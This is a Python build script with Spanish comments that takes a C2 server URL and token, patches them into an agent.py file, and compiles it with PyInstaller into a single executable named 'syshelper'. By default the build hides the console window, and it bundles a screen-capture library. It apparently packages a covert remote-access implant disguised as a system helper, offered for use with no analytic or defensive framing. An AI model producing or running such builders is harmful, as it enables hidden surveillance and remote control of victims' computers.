#!/usr/bin/env python3
"""Compila agent.py con C2_URL y token embebidos. Uso: python build_exe.py https://tu-url token"""
import sys, subprocess
from pathlib import Path

if len(sys.argv) < 3:
    print("uso: python build_exe.py <C2_URL> <AGENT_TOKEN> [--console]")
    sys.exit(1)

url, token = sys.argv[1].rstrip("/"), sys.argv[2]
console = "--console" in sys.argv

src = Path("agent.py").read_text(encoding="utf-8")
src = src.replace('os.environ.get("C2_URL", "http://127.0.0.1:8000")',
                  f'os.environ.get("C2_URL", "{url}")')
src = src.replace('os.environ.get("AGENT_TOKEN", "")',
                  f'os.environ.get("AGENT_TOKEN", "{token}")')
Path("_build_agent.py").write_text(src, encoding="utf-8")

cmd = [sys.executable, "-m", "PyInstaller", "--onefile", "--clean",
       "--collect-all", "mss", "--name", "syshelper"]
cmd.append("--console" if console else "--noconsole")
cmd.append("_build_agent.py")
subprocess.run(cmd, check=True)
print("\nListo: dist\\syshelper.exe")